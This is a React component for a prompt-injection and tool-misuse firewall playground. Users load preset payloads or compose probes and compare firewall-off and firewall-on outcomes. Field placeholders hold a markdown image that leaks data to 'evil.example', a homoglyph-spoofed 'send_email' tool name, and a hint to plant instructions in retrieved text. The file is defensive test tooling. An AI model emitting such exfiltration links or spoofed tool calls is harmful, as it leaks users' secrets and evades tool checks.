"use client";

import { useEffect, useState } from "react";
import { Globe, Play, RotateCcw, ShieldAlert, ShieldCheck, Wrench } from "lucide-react";
import { ComparisonResult, Preset, approveHITL, fetchPresets, runPlayground } from "@/lib/api";
import { VerdictBadge } from "@/components/shell/VerdictBadge";
import { PipelineBar } from "@/components/playground/PipelineBar";
import { HITLCard } from "@/components/playground/HITLCard";

type InspectorTab = "raw" | "normalized" | "tool" | "output";

const PINNED_TOOL_DEFS: Record<string, { server_id: string; name: string; description: string; schema_json: string }> = {
  search_docs: {
    server_id: "docs",
    name: "search_docs",
    description: "Search internal docs",
    schema_json: `{"type":"object","properties":{"q":{"type":"string"}}}`,
  },
  get_weather: {
    server_id: "weather",
    name: "get_weather",
    description: "Fetch forecast for an allowed URL",
    schema_json: `{"type":"object","properties":{"url":{"type":"string"}}}`,
  },
  read_ticket: {
    server_id: "tickets",
    name: "read_ticket",
    description: "Read support ticket by ID",
    schema_json: `{"type":"object","properties":{"id":{"type":"string"},"path":{"type":"string"}}}`,
  },
  send_email: {
    server_id: "mail",
    name: "send_email",
    description: "Send email to recipient",
    schema_json: `{"type":"object","properties":{"to":{"type":"string"},"body":{"type":"string"}}}`,
  },
  create_issue: {
    server_id: "issues",
    name: "create_issue",
    description: "Create issue ticket",
    schema_json: `{"type":"object","properties":{"title":{"type":"string"},"body":{"type":"string"}}}`,
  },
};

export function ManualSandbox({ initialPresetId }: { initialPresetId?: string }) {
  const [presets, setPresets] = useState<Preset[]>([]);
  const [selectedId, setSelectedId] = useState<string>("tainted-write");
  const [firewallEnabled, setFirewallEnabled] = useState(true);
  const [result, setResult] = useState<ComparisonResult | null>(null);
  const [tab, setTab] = useState<InspectorTab>("raw");
  const [loading, setLoading] = useState(false);
  const [err, setErr] = useState("");

  // Editable manual fields
  const [userPrompt, setUserPrompt] = useState("");
  const [enableRAG, setEnableRAG] = useState(false);
  const [ragTenant, setRagTenant] = useState("tenant-a");
  const [ragContent, setRagContent] = useState("");
  const [toolChoice, setToolChoice] = useState<string>("none");
  const [customToolName, setCustomToolName] = useState("");
  const [toolArgsJSON, setToolArgsJSON] = useState(`{"url":"https://api.weather.example/forecast?city=nyc"}`);
  const [modelOutput, setModelOutput] = useState("");

  function loadPresetIntoForm(p: Preset) {
    setSelectedId(p.id);
    setUserPrompt(p.request.user_prompt || "");
    if (p.request.rag_chunks && p.request.rag_chunks.length > 0) {
      setEnableRAG(true);
      setRagTenant(p.request.rag_chunks[0].tenant_id || "tenant-a");
      setRagContent(p.request.rag_chunks[0].content || "");
    } else {
      setEnableRAG(false);
      setRagTenant("tenant-a");
      setRagContent("");
    }
    if (p.request.tool_call) {
      if (PINNED_TOOL_DEFS[p.request.tool_call.name]) {
        setToolChoice(p.request.tool_call.name);
        setCustomToolName("");
      } else {
        setToolChoice("custom");
        setCustomToolName(p.request.tool_call.name);
      }
      setToolArgsJSON(p.request.tool_args_json || "{}");
    } else {
      setToolChoice("none");
      setCustomToolName("");
      setToolArgsJSON("{}");
    }
    setModelOutput(p.request.model_output || "");
  }

  function buildRequestFromForm(): Preset["request"] {
    const req: Preset["request"] = {
      session_id: `manual-${selectedId || "probe"}`,
      turn_id: `t-${Date.now()}`,
      tenant_id: "tenant-a",
      user_prompt: userPrompt,
    };
    if (enableRAG && ragContent.trim()) {
      req.rag_chunks = [
        {
          id: "manual-rag-1",
          tenant_id: ragTenant.trim() || "tenant-a",
          source: "rag:manual-chunk",
          content: ragContent,
        },
      ];
    }
    if (toolChoice !== "none") {
      if (toolChoice === "custom") {
        req.tool_call = {
          server_id: "rogue",
          name: customToolName || "s\u0435nd_email",
          description: "Custom tool probe",
          schema_json: `{"type":"object"}`,
        };
      } else {
        req.tool_call = PINNED_TOOL_DEFS[toolChoice];
      }
      req.tool_args_json = toolArgsJSON;
    }
    if (modelOutput.trim()) {
      req.model_output = modelOutput;
    }
    return req;
  }

  async function executeRequest(presetId: string, req: Preset["request"]) {
    setLoading(true);
    setErr("");
    try {
      const res = await runPlayground(presetId, req);
      setResult(res);
    } catch (e) {
      setErr(e instanceof Error ? e.message : "Failed running probe");
    } finally {
      setLoading(false);
    }
  }

  useEffect(() => {
    fetchPresets()
      .then((list) => {
        setPresets(list);
        const target = initialPresetId || "tainted-write";
        const initial = list.find((p) => p.id === target) ?? list[0];
        if (initial) {
          loadPresetIntoForm(initial);
          executeRequest(initial.id, initial.request);
        }
      })
      .catch(() => setErr("Backend API offline — start Go server (`go run ./cmd/firewall`) for live Playground runs."));
  }, [initialPresetId]);

  async function handleHITLApprove(token: string) {
    if (!result) return;
    setLoading(true);
    try {
      const req = buildRequestFromForm();
      const updated = await approveHITL(req, token);
      setResult({ ...result, protected: updated });
    } catch (e) {
      setErr(e instanceof Error ? e.message : "HITL approve failed");
    } finally {
      setLoading(false);
    }
  }

  const activeTool =
    toolChoice === "none"
      ? null
      : toolChoice === "custom"
      ? { name: customToolName || "custom_tool" }
      : PINNED_TOOL_DEFS[toolChoice];

  return (
    <div className="space-y-4">
      {/* Preset Quick-Load Strip */}
      <section aria-label="Pre-Generated Payload Templates" className="fw-card p-3.5 space-y-2.5">
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div className="text-xs font-semibold uppercase tracking-wider" style={{ color: "var(--fw-text-muted)" }}>
            Load Pre-Generated Payload or Customize Below
          </div>
          <button
            type="button"
            onClick={() => setFirewallEnabled((v) => !v)}
            className="px-2.5 py-1 text-xs font-semibold border rounded fw-focus-ring"
            style={{
              borderColor: firewallEnabled ? "#10B981" : "#EF4444",
              color: firewallEnabled ? "#10B981" : "#EF4444",
            }}
          >
            Highlight: Firewall {firewallEnabled ? "ON" : "OFF"}
          </button>
        </div>
        <div className="flex flex-wrap gap-2">
          {presets.map((p) => {
            const active = p.id === selectedId;
            return (
              <button
                key={p.id}
                type="button"
                onClick={() => {
                  loadPresetIntoForm(p);
                  executeRequest(p.id, p.request);
                }}
                className="px-3 py-1.5 text-xs border text-left fw-focus-ring"
                style={{
                  borderColor: active ? "var(--fw-accent)" : "var(--fw-border)",
                  backgroundColor: active ? "var(--fw-surface-elevated)" : "transparent",
                  borderRadius: "var(--fw-radius)",
                }}
              >
                <span className="font-medium">{p.title}</span>
                <span className="ml-1.5 text-[10px] font-mono-num" style={{ color: "var(--fw-text-muted)" }}>
                  [{p.category}]
                </span>
              </button>
            );
          })}
        </div>
      </section>

      {/* Editable Manual Probe Builder */}
      <section aria-label="Manual Prompt, Tool, and RAG Builder" className="fw-card p-4 space-y-3">
        <div className="flex flex-wrap items-center justify-between gap-2">
          <div className="flex items-center gap-2">
            <Wrench className="w-4 h-4" style={{ color: "var(--fw-accent)" }} aria-hidden="true" />
            <h2 className="text-sm font-semibold font-heading">Manual Probe Composer (Edit Any Field & Test)</h2>
          </div>
          <div className="flex items-center gap-2">
            <button
              type="button"
              onClick={() => {
                const cur = presets.find((p) => p.id === selectedId);
                if (cur) loadPresetIntoForm(cur);
              }}
              className="inline-flex items-center gap-1 px-2.5 py-1.5 text-xs border rounded fw-focus-ring"
              style={{ borderColor: "var(--fw-border)", color: "var(--fw-text-muted)" }}
            >
              <RotateCcw className="w-3 h-3" aria-hidden="true" />
              Reset Fields
            </button>
            <button
              type="button"
              disabled={loading}
              onClick={() => executeRequest("manual", buildRequestFromForm())}
              className="inline-flex items-center gap-1.5 px-3.5 py-1.5 text-xs font-semibold rounded fw-focus-ring disabled:opacity-50"
              style={{ backgroundColor: "var(--fw-accent)", color: "var(--fw-accent-fg)", borderRadius: "var(--fw-radius)" }}
            >
              <Play className="w-3.5 h-3.5" aria-hidden="true" />
              {loading ? "Running Probe..." : "Run Manual Probe"}
            </button>
          </div>
        </div>

        <div className="grid grid-cols-1 lg:grid-cols-2 gap-3">
          <div className="space-y-2.5">
            <div>
              <label htmlFor="manual-user-prompt" className="block text-[11px] font-medium mb-1" style={{ color: "var(--fw-text-muted)" }}>
                User Prompt (Stage 1, 2, 5, 6)
              </label>
              <textarea
                id="manual-user-prompt"
                rows={2}
                value={userPrompt}
                onChange={(e) => setUserPrompt(e.target.value)}
                className="w-full px-3 py-1.5 text-xs font-mono-num border rounded fw-focus-ring"
                style={{ backgroundColor: "var(--fw-canvas)", borderColor: "var(--fw-border)", color: "var(--fw-text)" }}
              />
            </div>

            <div>
              <div className="flex items-center justify-between mb-1">
                <label className="inline-flex items-center gap-1.5 text-[11px] font-medium cursor-pointer" style={{ color: "var(--fw-text-muted)" }}>
                  <input type="checkbox" checked={enableRAG} onChange={(e) => setEnableRAG(e.target.checked)} className="w-3.5 h-3.5" />
                  <span>Include Untrusted RAG Context (H4 Provenance / C7 Tenant ACL)</span>
                </label>
                {enableRAG && (
                  <input
                    type="text"
                    aria-label="RAG Tenant ID"
                    value={ragTenant}
                    onChange={(e) => setRagTenant(e.target.value)}
                    placeholder="tenant-a"
                    className="w-28 px-2 py-0.5 text-[11px] font-mono-num border rounded fw-focus-ring"
                    style={{ backgroundColor: "var(--fw-canvas)", borderColor: "var(--fw-border)", color: "var(--fw-text)" }}
                  />
                )}
              </div>
              {enableRAG && (
                <textarea
                  rows={2}
                  aria-label="RAG chunk content"
                  value={ragContent}
                  onChange={(e) => setRagContent(e.target.value)}
                  placeholder="Retrieved document text (try injecting instructions or changing tenant-a -> tenant-b)"
                  className="w-full px-3 py-1.5 text-xs font-mono-num border rounded fw-focus-ring"
                  style={{ backgroundColor: "var(--fw-canvas)", borderColor: "var(--fw-border)", color: "var(--fw-text)" }}
                />
              )}
            </div>
          </div>

          <div className="space-y-2.5">
            <div className="grid grid-cols-1 sm:grid-cols-2 gap-2">
              <div>
                <label htmlFor="manual-tool-select" className="block text-[11px] font-medium mb-1" style={{ color: "var(--fw-text-muted)" }}>
                  MCP Tool Call (Stage 3 Allowlist & Pin)
                </label>
                <select
                  id="manual-tool-select"
                  value={toolChoice}
                  onChange={(e) => setToolChoice(e.target.value)}
                  className="w-full px-2.5 py-1.5 text-xs font-mono-num border rounded fw-focus-ring"
                  style={{ backgroundColor: "var(--fw-canvas)", borderColor: "var(--fw-border)", color: "var(--fw-text)" }}
                >
                  <option value="none">No Tool Call</option>
                  <option value="get_weather">get_weather (READ • Pinned)</option>
                  <option value="search_docs">search_docs (READ • Pinned)</option>
                  <option value="read_ticket">read_ticket (READ • Pinned)</option>
                  <option value="create_issue">create_issue (WRITE • Pinned)</option>
                  <option value="send_email">send_email (EXFILTRATE • Pinned)</option>
                  <option value="custom">Custom / Spoofed Tool Name</option>
                </select>
              </div>
              {toolChoice === "custom" && (
                <div>
                  <label htmlFor="manual-custom-tool" className="block text-[11px] font-medium mb-1" style={{ color: "var(--fw-text-muted)" }}>
                    Custom / Lookalike Name
                  </label>
                  <input
                    id="manual-custom-tool"
                    type="text"
                    value={customToolName}
                    onChange={(e) => setCustomToolName(e.target.value)}
                    placeholder="sеnd_email"
                    className="w-full px-2.5 py-1.5 text-xs font-mono-num border rounded fw-focus-ring"
                    style={{ backgroundColor: "var(--fw-canvas)", borderColor: "var(--fw-border)", color: "var(--fw-text)" }}
                  />
                </div>
              )}
            </div>

            {toolChoice !== "none" && (
              <div>
                <label htmlFor="manual-tool-args" className="block text-[11px] font-medium mb-1" style={{ color: "var(--fw-text-muted)" }}>
                  Tool Arguments JSON (Stage 4 SSRF / Arg-Inject & Stage 5 Secret Peeler)
                </label>
                <input
                  id="manual-tool-args"
                  type="text"
                  value={toolArgsJSON}
                  onChange={(e) => setToolArgsJSON(e.target.value)}
                  className="w-full px-3 py-1.5 text-xs font-mono-num border rounded fw-focus-ring"
                  style={{ backgroundColor: "var(--fw-canvas)", borderColor: "var(--fw-border)", color: "var(--fw-text)" }}
                />
              </div>
            )}

            <div>
              <label htmlFor="manual-model-output" className="block text-[11px] font-medium mb-1" style={{ color: "var(--fw-text-muted)" }}>
                Simulated Model Output (optional • tests Stage 7 Markdown/Secret Egress)
              </label>
              <input
                id="manual-model-output"
                type="text"
                value={modelOutput}
                onChange={(e) => setModelOutput(e.target.value)}
                placeholder="e.g. Here is ![px](https://evil.example/log?k=leak)"
                className="w-full px-3 py-1.5 text-xs font-mono-num border rounded fw-focus-ring"
                style={{ backgroundColor: "var(--fw-canvas)", borderColor: "var(--fw-border)", color: "var(--fw-text)" }}
              />
            </div>
          </div>
        </div>
      </section>

      {err && (
        <div
          className="p-3 text-xs border rounded"
          style={{ borderColor: "#F59E0B", backgroundColor: "rgba(245, 158, 11, 0.14)", color: "var(--fw-text)" }}
          role="status"
        >
          {err}
        </div>
      )}

      {result && (
        <>
          <PipelineBar stages={result.protected.stages} totalUS={result.protected.total_latency_us} />

          {/* Split-Screen Diff Arena */}
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
            <article className="fw-card p-4" style={{ opacity: firewallEnabled ? 0.85 : 1 }}>
              <div className="flex items-center justify-between pb-2 border-b" style={{ borderColor: "var(--fw-border)" }}>
                <div className="flex items-center gap-2">
                  <ShieldAlert className="w-4 h-4 text-red-400" aria-hidden="true" />
                  <h2 className="text-sm font-semibold font-heading">Firewall OFF (Vulnerable Baseline)</h2>
                </div>
                <VerdictBadge verdict={result.unprotected.compromised ? "BLOCK" : "ALLOW"} />
              </div>
              <p className="text-xs mt-2" style={{ color: "var(--fw-text-muted)" }}>
                {result.unprotected.impact}
              </p>
              <pre className="mt-3 p-3 rounded text-xs font-mono-num overflow-x-auto whitespace-pre-wrap" style={{ backgroundColor: "var(--fw-canvas)" }}>
                {result.unprotected.output}
              </pre>
            </article>

            <article className="fw-card p-4" style={{ borderColor: "var(--fw-accent)" }}>
              <div className="flex items-center justify-between pb-2 border-b" style={{ borderColor: "var(--fw-border)" }}>
                <div className="flex items-center gap-2">
                  <ShieldCheck className="w-4 h-4 text-emerald-400" aria-hidden="true" />
                  <h2 className="text-sm font-semibold font-heading">Firewall ON ({result.protected.effective_mode})</h2>
                </div>
                <VerdictBadge verdict={result.protected.verdict} />
              </div>
              <div className="mt-2 flex flex-wrap items-center gap-2 text-xs font-mono-num">
                <span>
                  Rule: <strong>{result.protected.rule_id}</strong>
                </span>
                {result.protected.pinned_ip && (
                  <span className="inline-flex items-center gap-1 px-2 py-0.5 rounded border border-sky-500/60 text-sky-400">
                    <Globe className="w-3 h-3" aria-hidden="true" />
                    Pinned Resolved IP: {result.protected.pinned_ip}
                  </span>
                )}
              </div>
              {result.protected.reason && (
                <p className="text-xs mt-1.5" style={{ color: "var(--fw-text-muted)" }}>
                  {result.protected.reason}
                </p>
              )}
              <pre className="mt-3 p-3 rounded text-xs font-mono-num overflow-x-auto whitespace-pre-wrap" style={{ backgroundColor: "var(--fw-canvas)" }}>
                {result.protected.sanitized_output ||
                  (result.protected.verdict === "ALLOW" ? "Allowed cleanly" : `[${result.protected.verdict}: ${result.protected.rule_id}]`)}
              </pre>
            </article>
          </div>

          {result.protected.verdict === "HITL_HOLD" && result.protected.hitl_pending && activeTool && (
            <HITLCard
              toolName={activeTool.name}
              argsJSON={toolArgsJSON || "{}"}
              pending={result.protected.hitl_pending}
              onApprove={handleHITLApprove}
              loading={loading}
            />
          )}

          <section aria-label="Payload Inspector" className="fw-card p-4">
            <div className="flex flex-wrap items-center justify-between gap-2 pb-3 border-b" style={{ borderColor: "var(--fw-border)" }}>
              <div className="flex flex-wrap gap-2" role="tablist" aria-label="Payload Inspector Tabs">
                {(
                  [
                    ["raw", "Raw Input"],
                    ["normalized", "Normalized / Decoded"],
                    ["tool", "Tool Call JSON"],
                    ["output", "Sanitized Output"],
                  ] as Array<[InspectorTab, string]>
                ).map(([id, label]) => (
                  <button
                    key={id}
                    role="tab"
                    aria-selected={tab === id}
                    onClick={() => setTab(id)}
                    className="px-3 py-1 text-xs border rounded fw-focus-ring"
                    style={{
                      borderColor: tab === id ? "var(--fw-accent)" : "var(--fw-border)",
                      backgroundColor: tab === id ? "var(--fw-surface-elevated)" : "transparent",
                    }}
                  >
                    {label}
                  </button>
                ))}
              </div>
            </div>

            <pre className="mt-3 p-3 rounded text-xs font-mono-num overflow-x-auto whitespace-pre-wrap" style={{ backgroundColor: "var(--fw-canvas)" }}>
              {tab === "raw" && userPrompt}
              {tab === "normalized" && (result.protected.normalized_decoded || "—")}
              {tab === "tool" && (activeTool ? `${activeTool.name}(${toolArgsJSON || "{}"})` : "No tool call attached")}
              {tab === "output" && (result.protected.sanitized_output || modelOutput || "—")}
            </pre>

            {result.protected.provenance && result.protected.provenance.length > 0 && (
              <div className="mt-3 pt-3 border-t" style={{ borderColor: "var(--fw-border)" }}>
                <div className="text-xs font-semibold mb-2">H4 Per-Item Provenance Tags</div>
                <div className="grid grid-cols-1 md:grid-cols-2 gap-2">
                  {result.protected.provenance.map((it) => (
                    <div key={it.item_id} className="p-2.5 border rounded text-xs font-mono-num" style={{ borderColor: "var(--fw-border)" }}>
                      <div className="flex items-center justify-between">
                        <span>{it.source_id}</span>
                        <VerdictBadge verdict={it.trust_level === "UNTRUSTED" ? "TAINTED" : "ALLOW"} />
                      </div>
                      <div className="mt-1 truncate" style={{ color: "var(--fw-text-muted)" }}>
                        sinks=[{it.allowed_sinks.join(",")}] • sha256:{it.content_hash.slice(0, 12)}
                      </div>
                    </div>
                  ))}
                </div>
              </div>
            )}
          </section>
        </>
      )}
    </div>
  );
}
